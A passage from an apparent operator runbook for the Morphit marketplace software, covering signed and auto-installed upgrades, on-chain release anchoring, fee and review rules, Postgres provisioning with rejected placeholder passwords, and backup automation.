- A tarball whose own `release-info.json` names a different version is put back (exit 3).
- A signature (`.asc`) that is present but does not verify stops the upgrade. When the primary's `.sha256` is known, the bytes must match it even if a signature verifies.
- A release version or asset name that is not a plain version number / file name is refused.

**Rollback puts back files outside `/opt/morphit`.** When an upgrade rolls back, it now also restores the systemd units it refreshed (from `<unit>.bak`) and `/etc/morphit/relay.env` if this run's relay self-heal changed it, then runs `systemctl daemon-reload`.

**Upgrading: what the first upgrade to a new release still runs on old code.** `morphit-ops upgrade` is run by the version you have installed. Only the self-heal phase runs from the new release: the old binary re-executes the freshly built one with a 300-second limit. So on the upgrade *to* v1.18.0 from 1.17.x:
- The checks above (indexer authentication, no downgrades, invalid-signature refusal, rollback restoring relay.env) are **not** in force yet. They protect the upgrades after v1.18.0.
- A hidden-only node downloads over the older Tor/I2P transport. That transport can wait indefinitely on a peer that sends headers and then stalls; if the download seems stuck for many minutes, press Ctrl-C and run the upgrade again.
- On a hidden-only 1.17.x node, the old release monitor may not report v1.18.0 at all. Tor-only operators should be told about the release directly.
- If the new build fails, or the self-heals run past 300 seconds, the old binary runs its own, older self-heals instead. A 1.17.x binary has no relay heal, so the relay heal is skipped until the next upgrade.
- If that older rollback runs after the relay heal, restore the relay file by hand (see section 51, "If you roll back to a release before v1.18.0").

**Security releases install themselves (since v1.24.7).** Every morning after the night's restart window (05:15 by the server's clock, plus up to 45 minutes) `morphit-auto-install.timer` asks whether a newer release should be installed now, and if so runs the ordinary `morphit-ops upgrade --yes`: the same checks as by hand, a backup first, a rollback when a step fails. Its output goes to `/var/log/morphit/auto-install.log`.
- **Which releases.** `MORPHIT_AUTO_INSTALL_RELEASES` in `/etc/morphit/updates.env` (§37.2): `security` (the default) installs a release whose on-chain record says `"security": true`; `all` installs every newer release; `off` leaves upgrades to you.
- **Where "security" comes from.** Only from the release record this server verified: the transaction in its block, signed by @morphit's pinned posting key (the check above). Never from an RPC node's answer, the indexer's `/v1/release` or the release page. The maintainer sets it with `--security` in the release ceremony (`scripts/eli5-release.sh`). Older servers ignore the field.
- **Why.** BunkerWeb and the frontend's nginx are container images each release pins: their security fixes reach a server only in a new release.
- **Alerts.** A release installed by itself goes to the daily digest (`auto-install:auto_install_done`), as does a security release found by the twice-daily release check (`release:release_installs_tonight` instead of `release_available`). An install that did not finish is a WARN with the log (`auto_install_failed`). A record that failed its check is CRITICAL and installs nothing (`auto_install_refused`): that is what a stolen key or a forgery looks like.
- **By hand.** `sudo systemctl start morphit-auto-install.service` runs the early-morning check now; `systemctl list-timers morphit-auto-install.timer` shows the next run.

## 26. Release signing (SHA-256 + GPG)

> **The canonical release is built by CI, not by hand.** When you push a
> signed tag, `.forgejo/workflows/release.yml` builds the tarball, hashes
> it (SHA-256), signs it if a signing secret is set, **publishes the
> Forgejo release, attaches the assets, and writes the on-chain
> `distribution-anchor.env`** — the bytes people download come from that
> job, and the ELI5 release ceremony fetches the anchor it wrote. You
> normally never run `release-sign.sh`. It builds the tarball a different
> way (`git archive`), so its SHA-256 does **not** match the CI-published
> file; keep it only as an offline / air-gapped fallback, and never anchor
> its hash on-chain for a CI release. The rest of this section documents
> that fallback tool.

When you publish a Morphit release tarball, sign it.  Users
verifying their downloads against tampering need an
authoritative source-of-truth, and your signing key
fingerprint is that source-of-truth.

### How it works

The script `scripts/release-sign.sh` produces:

- `morphit-v$VERSION.tar.gz` — the source release
- `*.sha256` and `*.sha512` files — independent hash records
- `*.asc` — detached ASCII-armored GPG signature on the tarball
- `CHECKSUMS` — one-file manifest combining the SHAs
- `CHECKSUMS.asc` — detached signature on the CHECKSUMS file

A user can verify with:

```sh
sha256sum -c morphit-v1.2.3.tar.gz.sha256
gpg --verify CHECKSUMS.asc CHECKSUMS
```

### Operator workflow

1. **Tag the release in git.**  Use semver: `git tag v1.2.3`.
2. **Run the signing script.**
   ```sh
   ./scripts/release-sign.sh
   ```
   The script reads the version from `package.json` (or
   accepts `./scripts/release-sign.sh v1.2.3` as override).
3. **Verify the artifact yourself before publishing.**
   ```sh
   cd release
   sha256sum -c morphit-v1.2.3.tar.gz.sha256
   gpg --verify morphit-v1.2.3.tar.gz.asc \
                morphit-v1.2.3.tar.gz
   ```
4. **Upload to forgejo's releases page.**  Drop all six
   files (tarball + .sha256 + .sha512 + .asc + CHECKSUMS +
   CHECKSUMS.asc) into the Forgejo release UI.
5. **Broadcast a `morphit_release_v1` op on the Blurt chain.**
   This puts the SHA-256 on-chain so the frontend can verify
   served bundles against it.  See
   `apps/indexer/src/indexer/handlers/release.ts` for the op
   shape.

### Setting up the GPG key

If you don't have a project signing key yet:

```sh
gpg --quick-generate-key "Morphit Releases <releases@your-instance>" rsa4096 sign 2y
gpg --list-secret-keys --keyid-format=long
```

Note the long key ID (16-char hex).  Set it as the default
for the release script:

```sh
export MORPHIT_GPG_KEY=<your-key-id>
./scripts/release-sign.sh
```

Then **publish the public key** somewhere durable — your
forgejo profile, a keyserver (`gpg --send-keys <id>` to
keyserver.ubuntu.com), and the Morphit `/security` page.
Users compare against THIS fingerprint to know they're
verifying the right key.

### Why both SHA-256 and GPG?

SHA-256 alone tells the user the file matches a published
hash.  GPG additionally tells them WHO published the hash
(provided they trust the key).

If your GPG key is compromised, an attacker can only sign
new bad releases — past releases verified against archived
hashes (e.g. on the Blurt chain via `morphit_release_v1`)
remain valid.  Publishing the SHA-256 on-chain at release
time creates a tamper-evident timestamp.

### What gets signed at the chain layer too

The frontend bundle (apps/web/build/) has its own per-file
SHA-256 manifest at `verify.json`, generated post-build by
`scripts/build-verify-json.mjs`.  The whole manifest is then
referenced by a `morphit_release_v1` chain op signed by the
project's **private** posting key (WIF).  See
`apps/indexer/src/indexer/handlers/release.ts` for the
chain-side handler.

This means there are TWO independent verification paths:

1. **Source release**: GPG signature on the tarball/CHECKSUMS
2. **Frontend bundle**: chain-published manifest hash

Both should match.  If they don't, something's off — escalate.

### Decentralized distribution (the source, on many hosts + anchored on-chain)

The source is public on Forgejo, but a single git host is a
single point of failure and censorship.  Decentralized
distribution keeps the **same signed code** on independent
hosts and anchors a verifiable pointer to it on the Blurt
chain, so anyone can obtain the code from whatever host is
reachable and PROVE it is the unmodified release.

Three moving parts:

1. **Build** — AUTOMATIC. The signed tag (Block 2) starts
   `release.yml`, which builds the tarball and its `.sha256` and
   writes `distribution-anchor.env` (the tarball's
   `source_sha256`, the pinned tag signer's `gpg_fingerprint`,
   the `mirrors` list and the release's IPFS CID). A `.asc` is
   attached only when CI holds the signing key; without it the
   anchor names the tag signer instead, and nothing waits on a
   laptop.
2. **Mirror** — AUTOMATIC. Forgejo push-mirrors every commit
   and the signed tag to the other git hosts, and every Morphit
   instance's Kubo pins the release directory by its CID (your
   release box seeds it when it upgrades, in Block 5). If
   `release.yml` could not compute the CID, Block 3's payload line
   stops and prints a command for morphit.io that seeds the release
   (installing nothing) and prints the CID to pass with `--ipfs-cid`.
3. **Anchor** — broadcast `morphit_release_v1` with a
   `distribution` block carrying `source_sha256`,
   `gpg_fingerprint`, the `mirrors` list, and optionally
   `ipfs_cid`.  The block is public + verification-only — no
   secret is ever placed in it (same invariant as the treasury
   block).  Shape: `packages/release-schema/src/release.ts`
   (`ReleaseDistributionBlock`).

The ELI5 ceremony (`scripts/eli5-release.sh <version>`) now
prints these as Blocks 3–6, filled in and in order (payload,
broadcast, then the upgrade, which needs the on-chain record),
so the anchor values flow from the release job into the payload
build without hand-copying.

**Hotfix releases (v1.24.13).** `release.yml` normally runs the
smoke suite three times on the tagged commit before it publishes.
When a fix protects people now, print the ceremony with `--hotfix`:
Block 2 then signs the tag with the line `Hotfix: yes`, and the
suite runs once (the pulse 2 and pulse 3 jobs read the tag with
`scripts/ci-release-lane.sh` and end at once). Everything else is
as in any release: ci.yml's green run before the tag, the signature
check, the reproducible build, the on-chain record. Add `--security`
as well when servers should install it by themselves:

```sh
bash scripts/eli5-release.sh 1.2.4 "v1.2.4: the fix" --hotfix --security
```

Anyone can then verify what they got — **not** against any
Morphit server, so a compromised host can't fake a match.  Two
paths, depending on how they obtained the code:

```sh
git verify-tag v1.2.3                                  # a clone, from any mirror
node scripts/verify-download.mjs morphit-v1.2.3.tar.gz   # the release tarball
```

See `docs/VERIFY-YOUR-DOWNLOAD.md` for the full user-facing
guide.  Both trace back to the one key fingerprint you
published — which is now also anchored on-chain, so a hostile
mirror can't swap in its own key.

#### IPFS pin + a stable "always latest" IPNS name (optional, CI-automated)

The release workflow computes a content-addressed **IPFS CID** for
each release directory and repoints a **stable IPNS name** at it, so
`ipns://<name>` always resolves to the newest release.  Both are
additive to the git mirrors + the on-chain SHA-256, and neither can
ever fail a release (the steps are non-fatal).  The IPFS CID needs no
secret or account; the IPNS pointer is published only when you've set
the `MORPHIT_IPNS_KEY` secret.

- **IPFS CID (self-hosted — no pinning service)** — `release.yml`
  installs the pinned Kubo (v0.43.1, checksum-verified) and computes the
  DETERMINISTIC CID of a small **release directory** — the tarball
  (versioned + a stable `morphit-latest.tar.gz`), its `.sha256`, the release
  notes, a `README.md` and a deterministic `metadata.json` (signatures stay on
  the release page) — with `ipfs add
  --only-hash` (offline; no upload, no account, no secret).  That DIRECTORY
  CID is anchored on-chain as `ipfs_cid`.  The bytes are HOSTED by our own
  nodes: your release box seeds it once per release (`morphit-ops harden` →
  "Seed this release to IPFS", or `ops/ipfs/morphit-ipfs-seed.sh <tag>`), and
  every Morphit instance's Kubo pins it from the network.  Because the CID is
  deterministic, the seed box's `ipfs add` reproduces exactly the CID CI
  anchored (the seed asserts equality).  Since the ceremony broadcasts
  before morphit.io upgrades (2026-10-07), no box hosts the CID until that
  upgrade seeds it, so there is no public-gateway check before the
  broadcast; `scripts/verify-cid-public.sh <cid> <version> https://morphit.io`
  is an optional manual check after the upgrade (ceremony Block 5 note).
- **IPNS "always latest" (DHT-native — no DNS, no third party)** — run
  `npm ci --prefix scripts/ipns --ignore-scripts && node
  scripts/ipns/ipns-keygen.mjs` **once** on your release laptop (the IPNS
  tools have their own locked dependencies in `scripts/ipns/`).  It prints a
  PUBLIC `k51…` name and a SECRET base64 key.  Store the key as the
  `MORPHIT_IPNS_KEY` Actions secret (never commit it — same trust model as
  the @morphit WIF) and paste the `k51…` name into
  `apps/web/src/lib/ipns.ts` (`MORPHIT_IPNS_NAME`).  From then on every
  tagged release **signs** a fresh IPNS record *locally*
  (`scripts/ipns/ipns-sign.mjs`; the key is used only to sign and stays a CI
  secret), points the name at the new CID, and anchors the **signed
  record** on-chain as `distribution.ipns_record` (alongside `ipns_name`).
  Every Morphit instance then **rebroadcasts** that record to the public
  DHT on a ~4h timer — installed by the same `morphit-ops harden` → "Set up
  IPFS release hosting" step, so there is NO extra operator action, and the
  instance NEVER holds the key (it only relays what @morphit signed).  So
  `ipns://<name>` resolves over the public DHT for as long as one instance
  is alive — no DNS, no gateway, no third party — and no instance can
  repoint it.  Records live ~1 year and are re-signed every release, so the
  name never goes stale.  (There is **no DNSLink**: the native `ipns://`
  name IS the pointer.  On the download page this is the "IPNS (always
  latest)" card — which needs an IPFS-capable browser like Brave — beside
  an "IPFS (always latest)" gateway card that works in any browser.  w3name
  is gone: it stored records off the DHT, so public gateways never resolved
  them; it is now used only to parse the existing key.)

The `ipfs_cid` is the immutable per-release verification anchor;
`ipns_name` + `ipns_record` are the mutable discovery pointer (the
signed `ipns_record` is what every instance rebroadcasts to the DHT).
A copy fetched via any of them is still only trusted once it passes
the `source_sha256` + GPG checks.

## 27. Fees and rewards reference

The complete fee schedule, reward triggers, and operator
economics are in [`FEES-AND-REWARDS.md`](FEES-AND-REWARDS.md).

That document is the **single source of truth** with line-
number references back to the source code that defines each
figure.  If you're answering "how much does X cost" or "what
does the welcome bonus actually pay out", quote that doc, not
chat history or older copies of this runbook.

Headline numbers (for context — full breakdown in the doc):

- **Listing fee:** targets ~12.5¢ USD-equivalent in BLURT (~25¢ in
  BTC/XMR) — the canonical `LISTING_FEE_USD` in
  `@morphit/asset-registry`. Env base `MORPHIT_INDEXER_FEE_BASE_BLURT`
  (default 125 BLURT, ≈ the target at BLURT ≈ $0.001).
- **Stranger fee:** 5 BLURT for cold messages, escalates with abuse.
- **Featured-slot bid:** 50 BLURT/hour, ≥6 hours minimum.
- **Account-creation cost:** ~100 BLURT per signup (operator's
  biggest expense — paid by the relay account to the chain;
  user signs up free).
- **Welcome bonus:** 10 BLURT liquid + 10 BLURT Power on first
  completed trade.
- **Loyalty:** up to 1,260 BP delegated as cumulative fees
  cross 100/500/2,000/10,000 BLURT thresholds.
- **Operator earnings:** 90% of BLURT-paid listing fees,
  delivered **directly at payment time** via the fee split —
  90% to your fees account, 10% to the canonical treasury, in
  the user's own fee transaction (FEES-AND-REWARDS.md "How
  listing fees split" section). The canonical treasury keeps
  100% of BTC/XMR-paid fees; the BLURT/treasury asymmetry is
  structural, not greed.

The `fee-reward-copy-consistency-smoke` runs in the smoke
suite to detect drift between the source code and the
user-facing copy.  If you change a fee or reward in the code,
the smoke will fail until you update FEES-AND-REWARDS.md and
the relevant FAQ entries to match.

---

## 28. Operator-earnings monitoring

Your 90% is paid **directly, at payment time** — the user's fee
transaction sends 90% straight to your fees account
(`MORPHIT_INDEXER_FEE_RECIPIENT`) and 10% to the canonical
treasury, in the same transaction. There is no relay payout to
watch and nothing to reconcile: if an order verified, your 90%
already landed. So "monitoring earnings" is two independent things:

1. **The money** — the BLURT itself, which arrives in your fees
   account on-chain. Check its balance on a chain explorer
   (https://blocks.blurtwallet.com or similar) or in your wallet.
2. **The Operators page figures** — what `/v1/operators` shows for
   you: the orders carrying your `operator_tag`, and the BLURT that
   reached your fees account in Morphit fee payments. The earnings
   are computed from chain data, the same on every instance; the
   order count is each instance's own judgement and can differ a
   little. Display only, it does NOT move money.

### Verifying earnings are flowing

```
curl -s http://localhost:8081/v1/operators | jq '.operators[] | select(.tag == "yourtag")'
```

(There is no per-tag endpoint; `/v1/operators` lists every
registered operator.) Look for, under `stats`:
- `cumulative_blurt_earned` — the BLURT that reached your fees
  account in Morphit fee payments since you started (listing,
  first-contact and featured-slot fees; your 90% shares, or the
  whole fee if your fees account is `@morphit-fees`).
- `total_orders_attributed` — the orders carrying your tag whose fee
  this instance holds as paid (BLURT, BTC, XMR or a free first buy;
  verified or verified by attestation).

Right after an upgrade to v1.21.8 the indexer fills in the fee
payments it indexed before, by fetching them from the chain again
(`fee_legs_backfill_pass` in the indexer log); until that finishes,
`cumulative_blurt_earned` can be short. The figures are recomputed in
the background (`operator_stats_refreshed` in the indexer log) within a
minute of a new fee payment and at least every 10 minutes; `stats` is
missing for an operator not counted yet.

And separately, confirm the actual BLURT balance of your fees
account on-chain — that is the ground truth for the money.

### Reviews of a newcomer's first trade (waiver orders)

A newcomer's first order is a fee-waived BLURT buy, and until now no review
could cite it. From 2026-11-01 00:00 UTC (by block timestamp, the consensus-v2
activation time) a review may cite such an order when the trade is proven on
chain: the order was completed naming the other party, and that party sent the
order's owner at least 50.000 BLURT in one transfer, in a block stamped at or
after 2026-11-01 00:00 UTC and no earlier than the one that posted the order
(even earlier in that block), up to and including the review's block (even
later in that block). A review in the very block that posted the order is
refused. A transfer before 1 November never counts: an older trade counts once
the partner sends the owner at least 50.000 BLURT again from then on. Such a
review never pays the welcome bonus.

The indexer keeps, per owner and sender, the earliest such transfer in
`waiver_trade_transfers`, recorded as it applies each block. Nothing older is
ever read back from the chain, and there is nothing to wait for after an
upgrade: a node that replays the chain from the start and one that upgraded
before 1 November hold the same rows.

A reviewer can ask what happened to a review with
`GET /v1/feedback/status?reviewer=&subject=&order_permlink=` (see
`docs/API.md`).

### Repeat trades between the same two people (v1.23.5)

A reviewer's latest review of a trader counts in full, as before. Since
v1.23.5 an earlier one counts too, at half weight, when its trade is PROVEN —
both reviewed each other for that order, both reviews were admitted on the
strength of the same listing — one whose fee was paid in BLURT and posted
from 2026-11-01 on, or a proven first-buy waiver (a BTC or XMR fee is
verified by each indexer when it gets to it, so it never decides this) — its owner completed it naming the other,
and both reviews came within 7 days of the completion — and it is at least 72 hours from the reviewer's other counted
reviews of that trader.

- Whether a trade is proven is worked out from the reviews and orders each
  time it is needed. Each review records the order that admitted it
  (`feedback.order_account`), and each order when its partner was named
  (`orders.counterparty_named_at`; the upgrade fills this in from the
  completion ops your indexer holds).
- What each review weighs is stored (`feedback.review_weight`) and worked out
  again whenever a review or a completion between the two arrives.
- At every start the indexer also, before it applies a block:
  - records when each order's partner was named, for orders without that
    time (from the completion ops it holds): log `order_naming_times_set`;
  - records the admitting order of any review from before 2026-11-22 without
    one (the reviews from before v1.23.5, or written by an older version
    after a rollback): log `review_order_accounts_set`;
  - works out every review's weight (`review_weights_worked_out`, only when
    something changed);
  - at the first start of v1.23.5, and after an older version has applied
    blocks, re-checks the Signal B and D flags a proven trade could make
    wrong (`review_signals_redone`).
  These are display only; a failure is logged and tried again at the next
  start. Until the first start finishes them, ratings count only each
  reviewer's latest review, as before v1.23.5.
- The reputation receipt shows each review's weight and whether its trade is
  proven.

Signals B (reciprocity) and D (concentration) leave a pair's proven trades out
of that pair's own count (everything else they measure is unchanged), so two
people who trade with each other often are not flagged. The review and
partner-name gate does the same for ops in blocks stamped at or after
**2026-11-22 00:00 UTC** (the v1.23.5 activation time), counting as proven
only trades whose two reviews both come from then on: it then accepts reviews
and partner names an older indexer refuses, so **every indexer must run
v1.23.5 or later before then**, or it will disagree with the others about
those reviews. An indexer that an older release ran past that time refuses to
start on v1.23.5 (`repeat_trades_gap`) until it is re-indexed from before it
or restored from a snapshot, the same as the waiver-evidence guard.

From **2027-01-05 00:00 UTC** (the v1.24.12 activation time, by block time) a
BLURT transfer can prove a trade: when the two have talked about the order in
the chat but not enough for the chat rule (2 messages each way, 15 minutes or
more apart), at least 50 BLURT sent between them in one transfer, after the
order was posted, admits the partner name on completion and the review. The
indexer records such transfers (`trade_transfers`, migration v78) as it applies
each block, so **every indexer must run v1.24.12 or later before then**, or it
will refuse partner names and reviews the others accept. An indexer that an
older release ran past that time refuses to start on v1.24.12
(`trade_evidence_gap`, `TradeEvidenceGapError`); its message gives the two ways
on: `sudo morphit-ops fast-sync` from a snapshot made by v1.24.12 or later, or
the reset (§46), which replays the chain with this version and so records the
transfers.

From **2027-01-12 00:00 UTC** (the v1.24.15 activation time, by block time) a
newcomer who never comes back cannot hold up the review of the partner who paid
for their free first order: the review counts without the order being completed,
for the first partner who sent them at least 50 BLURT in one transfer and whom
they wrote to about that order. One free order still gives one partner's
reviews. This accepts reviews an older indexer refuses, so **every indexer must
run v1.24.15 or later before then**. An indexer that an older release ran past
that time refuses to start on v1.24.15 (`first_partner_gap`,
`FirstPartnerGapError`), with the same two ways on: `sudo morphit-ops
fast-sync` from a snapshot made by v1.24.15 or later, or the reset (§46).

### If the money didn't arrive

The 90% is a transfer inside the user's fee transaction, so if it
didn't arrive, the fee transaction itself must have failed — which
means the order never reached `fee_status='verified'`:

1. **Does your fees account exist on chain?** The 90% transfer is
   addressed to `MORPHIT_INDEXER_FEE_RECIPIENT`. If that account
   doesn't exist on Blurt, the chain rejects the whole fee
   transaction, so the order can't verify. Create the account
   before your first fee, or fix a typo'd name (`morphit-ops
   edit` → **Fees account**), then restart the indexer.
2. **Check the boot warning.** If the indexer logged
   `fee_recipient_invalid` at boot, your configured name was
   rejected and fees fell back to the canonical `@morphit-fees`.
   The frontend pays exactly what your indexer verifies against,
   so they never silently disagree — but a rejected name means
   you're donating your fees to canonical until you fix it.
3. **Inspect a recent order's fee transaction** on a chain
   explorer: it should contain a `transfer` of ~90% of the fee to
   your account and ~10% to `@morphit-fees` (or a single 100%
   transfer to `@morphit-fees` if you run the canonical account).
4. **Is your fees account in your on-chain registration?**
   `sudo morphit-ops status` (on the server) says so. If it is not,
   other instances hide your users' BLURT-paid orders (they still
   show on yours) — run `sudo morphit-ops register` on the server.
   Once it is, your earlier live orders appear there too, within minutes (FEES-AND-REWARDS.md, "Orders paid
   before the operator registered").

### If the Operators page figures look wrong (but the money arrived)

The money and the page are independent: the split pays your fees
account whatever the page shows. If your balance grows but your entry
in `/v1/operators` does not:

1. **Is your fees account in your on-chain registration?** Earnings
   are credited by the fees account the BLURT reached, as registered
   on chain (`fee_account` in your `/v1/operators` entry).
   `sudo morphit-ops status` (on the server) says whether it is; if
   not, run `sudo morphit-ops register` on the server. Payments from
   before your first registration that name your tag are credited to
   the first account you register.
2. **Did the order op include your tag?** The order count follows
   the tag. Inspect a recent order op's payload on a chain explorer —
   its `operator_tag` must match your registered tag exactly. If it
   is missing, check `MORPHIT_INSTANCE_OPERATOR_TAG` in
   `/opt/morphit/morphit.config.env` and confirm the indexer was
   restarted.
3. **Is the back-fill still running?** After the upgrade to v1.21.8,
   look for `fee_legs_backfill_pass` and `fee_legs_fetch_failed` in
   the indexer log. A block whose transactions failed three times in
   a row is set aside and tried again every 10 minutes.
4. **Is the payment recorded?**
   ```
   sudo -u postgres psql morphit_indexer -c \
     "SELECT p.kind, p.payer, p.operator_tag, l.recipient, l.amount_milli \
        FROM fee_payment_legs l JOIN fee_payments p USING (block_num, trx_in_block, op_in_trx) \
       WHERE l.recipient = 'yourfeesaccount' ORDER BY l.block_num DESC LIMIT 5;"
   ```

### Edge cases to know about

**Operator deactivation.** If `operators.is_active = FALSE` for
your row (a future moderation feature), you are listed below the
active operators; any fees your account already received (they were
paid directly) stay yours. There is no pending balance to strand.

**Self-dealing / mis-tagging.** If a hostile user lists orders
through your instance carrying a *different* operator's tag, that
other operator gets the order count — but the **money** still splits
to *your* instance's fees account (the split follows your configured
recipient, not the tag) plus the canonical 10%, and the earnings
follow the money. So mis-tagging can only move the order count, never
the fees or the earnings. `fee_payments.operator_tag` shows which tag
each payment named.

## 29. Running a second instance — DO NOT share relay accounts

A natural question from operators considering running a
second instance (different domain, different VPS, different
host): "Can I just reuse my existing `@my-relay` and
`@my-fees` accounts, point both deployments at them, and
run two frontends in parallel?"

**Short answer: NO.** The chain itself doesn't reject the
attempt, but the two relays will conflict in ways that
silently corrupt user signups, cause double-spends on the
welcome-bonus drainer, and halve your abuse defenses.
This applies whether the "second instance" is a competing
brand or just a backup deployment — running two relays
signing with the same active key concurrently is broken.

### Why it breaks

**Drainer-queue double-spend.**  When a user X signs up via
Instance A and later completes their first trade, Instance
A's indexer atomically flips X's `first_trade_complete_at`
in A's Postgres and queues two `relay_pending_transfers`
rows for the welcome bonus (10 BLURT liquid + 10 BLURT
vesting).  Instance B's indexer, watching the same chain,
sees the same feedback op and atomically flips X's
`first_trade_complete_at` in B's Postgres (different
database, different guard, no cross-instance coordination)
and queues another two transfers in B's queue.  Now
**both** drainers, both signing as `@my-relay`, broadcast
their transfers.  The chain accepts both — they're
distinct transactions.  User X walks away with 20 BLURT
liquid + 20 BLURT vesting instead of 10 + 10.  Multiplied
across thousands of first-time traders, this drains the
relay account twice as fast as it should.

**Same problem on every other queued payout.**  The
welcome-bonus case above is just one example — the same
double-broadcast pattern applies to **every** transfer
the drainer queues: loyalty milestone BP delegations,
waiver bonuses, the
1-BLURT auto-refill dust.  Every single one of these
will fire from both relays independently because each
indexer's queue is local.  The chain is happy to accept
duplicate-payload transfers as long as the trx hashes
differ (different block refs make them differ
trivially), so there's no chain-level protection.

**Concurrent transaction signing race on retries.**  Blurt
uses TaPoS (transactions-as-proof-of-stake): every signed
op carries a `ref_block_num` / `ref_block_prefix` plus an
expiration window (default ~60 s).  Independent ops from
each relay land fine.  But on **retries** of the same op
(transient RPC failure, exponential backoff), if both
relays happen to sign the same operation with the same
ref-block, the chain rejects the second as a duplicate
trx hash — and the relay that retried thinks the signup
or transfer failed even though it already landed.  The
user sees "signup failed" while the account exists on
chain.  Hard to debug, easy to repeat, no telemetry to
catch it.

**Halved abuse defenses.**  The daily signup ceiling
(`max_signups_per_day`), per-IP invite-token spacing,
and Altcha PoW challenge counters all live in each
instance's own Postgres.  Two instances sharing a relay
account means an attacker gets two independent budget
pools — you've doubled your daily Sybil cap without
realizing it.

**Fee collection (the read-only side) is fine.**
`@my-fees` only RECEIVES transfers from users posting
orders; it never signs anything from the relay.  Two
indexers reading the same fee account's incoming transfer
stream is harmless — they're both observing the chain,
not writing to it.

### What to do instead

If you want to run a second instance:

1. **Generate fresh accounts for the second relay.**  Use
   `@my-relay-2` (active key separate from the first), and
   either share `@my-fees` (if you want one treasury for
   both deployments) or use `@my-fees-2`.
2. Each instance gets its own Postgres database, its own
   federation registration (`morphit_operator_register_v1`
   with a distinct operator tag), its own setup wizard
   run.
3. Both indexers read the same chain, so the orderbook is
   federated automatically — that's the design.

If you want a hot-standby DR setup (one relay live, one
ready to take over if the first dies), the standard
pattern is **shared Postgres + active/passive relay
processes** with a leader-election lock, NOT two
independently signing relays.  That's an unbuilt feature
on the backlog — for now, plan for restore-from-backup
rather than live failover.

## 30. Postgres provisioning — the password sentinel and the init script

The repo ships `ops/postgres/init.sql` to provision the
`morphit_indexer` Postgres role and database with the
correct privileges.  It is **opinionated about passwords**:
the script reads the password from the
`MORPHIT_INDEXER_DB_PASSWORD` environment variable and
refuses to run if the variable is unset, empty, or set to
one of the well-known placeholder strings that have
appeared in this repo's example `.env` files.

The reject list (kept in sync between the SQL script, the
indexer's Zod config, the relay's Zod config, and the
`db-password-placeholder-smoke`):

- `CHANGEME`
- `CHANGE_ME`
- `CHANGE_ME_BEFORE_PRODUCTION`
- `__SET_BEFORE_DEPLOY__`
- `password`
- `postgres`

This catches the most common pre-launch mistake: copying
`ops/env/indexer.env.example` to `/etc/morphit/indexer.env`
without editing the password line.  Boot of either the
indexer or the relay will refuse to proceed if any of
these strings appear in the password component of the
DATABASE_URL.

### Provisioning procedure

```
# 1. Pick a strong password — at least 32 chars, mixed
#    classes, generated by `openssl rand -base64 32` or
#    similar.  Record it in your password manager.
export MORPHIT_INDEXER_DB_PASSWORD='<generated>'

# 2. Run the init script as the postgres superuser. The -E
#    flag preserves your env var across the sudo boundary.
sudo -E -u postgres psql -f ops/postgres/init.sql

# 3. Construct the DATABASE_URL with that password and
#    write it into the indexer's env file (the units read
#    /etc/morphit/indexer.env and /etc/morphit/relay.env):
echo "MORPHIT_INDEXER_DATABASE_URL=postgresql://morphit_indexer:${MORPHIT_INDEXER_DB_PASSWORD}@localhost:5432/morphit_indexer" \
    | sudo tee -a /etc/morphit/indexer.env >/dev/null

# 4. Unset the env var so the password isn't sitting in
#    your shell history or process environment.
unset MORPHIT_INDEXER_DB_PASSWORD

# 5. Lock the env files down: root-owned, readable by the
#    services' shared group only (the units' pre-start helper
#    also enforces this on every start).
sudo chown root:morphit /etc/morphit/indexer.env /etc/morphit/relay.env
sudo chmod 0640 /etc/morphit/indexer.env /etc/morphit/relay.env
```

### What the script does

1. **Reads `MORPHIT_INDEXER_DB_PASSWORD` from the env**
   via `\getenv`. Defaults the psql variable to empty
   string so an unset env var falls through to the same
   reject branch as an empty value (clean exit code, no
   `\quit`-without-status footgun).
2. **Rejects empty / placeholder values via a `DO` block**
   that calls `RAISE EXCEPTION` with a human-readable
   message. Exit code is 3 (psql's standard "SQL error")
   so automated runners can detect failure.
3. **Creates the `morphit_indexer` role** with the
   provided password.
4. **Creates the `morphit_indexer` database** owned by
   that role, encoded UTF-8, locale `en_US.UTF-8`.
5. **Locks down the role**: `NOSUPERUSER NOCREATEDB
   NOCREATEROLE`. The role owns its own database so it
   can run migrations, but cannot create other databases
   or roles.
6. **Resets the session GUC** so the password doesn't
   linger in the connection.

### Runtime guardrails

The same reject list is enforced at boot time:

- `apps/indexer/src/config/index.ts` Zod schema refuses
  to accept a `MORPHIT_INDEXER_DATABASE_URL` whose
  password component is one of the placeholders.
- `apps/relay/src/config/index.ts` enforces the same
  refinement on `MORPHIT_RELAY_DATABASE_URL`.

If you forget to edit the example file, the indexer or
relay will fail at startup with a clear error message
instead of running on a guessable password. CI also
catches re-introduction of any placeholder string in
tracked source via the `db-password-placeholder-smoke`.

### Rotating the password later

The same procedure works for rotation. The role already
exists, so use `ALTER ROLE` instead of `CREATE ROLE`:

```
sudo -u postgres psql -c "ALTER ROLE morphit_indexer PASSWORD '<new-pw>';"
```

Then update the DATABASE_URL in both env files and
restart indexer + relay. The Zod schemas re-validate at
boot — there's no in-memory cached connection string.

---

## 31. Daily DB backup automation

Promoted from a copy-paste recipe in `docs/RUN-A-MORPHIT-NODE.md` to a first-class wizard step (2026-05-04). The shipped files:

```
ops/backup/morphit-backup.sh      # the script (shipped, generic)
ops/backup/backup.env.example     # config template
ops/systemd/morphit-backup.service  # systemd oneshot service
ops/systemd/morphit-backup.timer    # daily at 04:00 local
```

### Verifying backups ran (status dashboard)

`sudo morphit-ops status` (menu: "Status dashboard") ends with a **Backups** section that lists the backup directory and the **3 most recent** backup files — each with its age and size — so you can confirm at a glance that the timer is actually producing backups. It resolves the directory from `MORPHIT_BACKUP_DIR`, else `BACKUP_DIR` in `/etc/morphit/backup.env`, else the default `/home/morphit/backups`. The section prints the on-disk path so you can copy a file off the host to download it or hand it to a developer. If your server still lets root log in with a key, on your laptop: `scp -O root@<server>:<file> .` (`-O` because hardened servers turn SFTP off). The hardening step turns root login off (`PermitRootLogin no`) once a non-root login with an SSH key exists; then copy it in three steps. On your server: `sudo install -m 0600 -o <your-login> <file> /tmp/`. On your laptop: `scp -O <your-login>@<server>:/tmp/<filename> .`. Then, on your server, delete that copy: `rm /tmp/<filename>` (a backup holds your whole database). It is read-only — it never creates, deletes, or rotates backups; rotation stays the timer's job. (`--json` includes the same data under a `backups` key for scripting.)

### Wizard flow

`morphit-ops init` step 17 asks: "Enable daily DB backup automation?" — default **Yes**. If yes, also asks for:

- Backup directory (default `/home/morphit/backups`)
- Retention days (default 30)

